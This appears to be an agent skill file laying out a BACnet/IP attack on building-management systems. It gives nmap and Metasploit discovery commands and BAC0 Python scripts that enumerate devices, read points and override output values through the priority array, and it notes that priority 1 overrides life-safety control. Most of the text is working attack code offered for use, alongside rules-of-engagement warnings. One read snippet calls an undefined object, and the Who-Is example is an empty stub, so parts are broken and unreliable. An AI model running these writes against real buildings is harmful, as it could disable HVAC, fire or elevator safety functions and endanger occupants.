---
name: ics-bacnet
description: "BACnet/IP attack skill — device discovery, object enumeration, property read/write, priority-array manipulation, BACnet routing, Who-Is/I-Am abuse."
metadata:
  subdomain: ics-ot
  tags: [bacnet, bms, building-automation, hvac, ics, ot, port-47808]
  mitre_ics_attack: [T0801, T0802, T0855, T0836, T0831, T0861]
---

# BACnet/IP Attack

BACnet (Building Automation and Control Networks) is the dominant protocol for Building Management Systems (BMS) controlling HVAC, lighting, fire alarm, access control, and elevators. BACnet/IP runs over **UDP port 47808 (0xBAC0)**. No authentication in standard BACnet/IP. Write operations use a priority array — higher priority overrides lower.

> **Safety Warning:** BACnet controls building safety systems (fire alarms, smoke dampers, elevator recall). Unauthorized writes can create life-safety hazards. ALWAYS confirm RoE.

## Common Ports
- **47808/udp** — BACnet/IP (standard)
- **47809/udp** — BACnet/IP (alternate)

## Discovery

```bash
# Nmap BACnet discovery
nmap -p 47808 -sU --open --script=bacnet-info 10.0.0.0/24

# BACnet Who-Is broadcast
python3 -I -c '
from bacpypes.pdu import GlobalBroadcast
from bacpypes.apdu import WhoIsRequest
from bacpypes.app import BIPSimpleApplication
from bacpypes.local.device import LocalDeviceObject
# Note: bacpypes requires proper network setup
# Alternative: use bacnet-scan or nmap
'

# Metasploit BACnet scanner
msfconsole -q -x "use auxiliary/scanner/scada/bacnet_device_discovery; set RHOSTS 10.0.0.0/24; run; exit"
```

## Object Enumeration

```python
# BAC0 library — enumerate all objects on a device
python3 -I -c '
import BAC0

# Connect to BACnet network
bacnet = BAC0.connect(ip="LOCAL_IP/24", port=47808)

# Discover devices
devices = bacnet.discover()
print(f"Discovered {len(devices)} devices")
for d in devices:
    print(f"  Device: {d}")

# Read device properties
device = BAC0.device("TARGET_IP", 100, bacnet)  # IP, device_id, network
print(f"Object Name: {device.properties.objectName}")
print(f"Object List:")
for obj in device.properties.objects_list:
    print(f"  {obj}")

bacnet.disconnect()
'
```

## Property Read

```python
# Read BACnet object properties
python3 -I -c '
import BAC0

bacnet = BAC0.connect(ip="LOCAL_IP/24", port=47808)

# Read analog value
val = cycler.read("TARGET_IP analogValue 1 presentValue")
print(f"Analog Value 1: {val}")

# Read binary output state
state = bacnet.read("TARGET_IP binaryOutput 1 presentValue")
print(f"Binary Output 1: {state}")

# Read temperature setpoint
sp = bacnet.read("TARGET_IP analogValue 10 presentValue")
print(f"Temperature Setpoint: {sp}")

# Read priority array (shows who controls the output)
priority = bacnet.read("TARGET_IP analogOutput 1 priorityArray")
print(f"Priority Array: {priority}")

bacnet.disconnect()
'
```

## Property Write (HIGH RISK — RoE Required)

```python
# Write to BACnet object — uses priority array
python3 -I -c '
import BAC0

bacnet = BAC0.connect(ip="LOCAL_IP/24", port=47808)

# Read original value
original = bacnet.read("TARGET_IP analogOutput 1 presentValue")
print(f"Original: {original}")

# Write at priority 8 (manual operator level)
bacnet.write("TARGET_IP analogOutput 1 presentValue 72.0 - 8")
print("Written: 72.0 at priority 8")

# Verify
new_val = bacnet.read("TARGET_IP analogOutput 1 presentValue")
print(f"Verified: {new_val}")

# RESTORE — relinquish at priority 8 (removes override)
bacnet.write("TARGET_IP analogOutput 1 presentValue null - 8")
print("Relinquished priority 8 — restored automatic control")

bacnet.disconnect()
'
```

## Priority Array Manipulation

BACnet uses a 16-level priority array (1=highest, 16=lowest):
- Priority 1: Manual-Life Safety
- Priority 2: Automatic-Life Safety
- Priority 5: Critical Equipment Control
- Priority 8: Manual Operator
- Priority 9-16: Various automation levels

Writing at a higher priority overrides all lower priorities. Writing at priority 1 overrides everything.

## MITRE ICS ATT&CK Mapping
- **T0801** — Monitor Process State
- **T0802** — Automated Collection
- **T0855** — Unauthorized Command Message (Who-Is/I-Am, write)
- **T0836** — Modify Parameter (property write, priority manipulation)
- **T0831** — Manipulation of Control
- **T0861** — Point & Tag Identification (object enumeration)
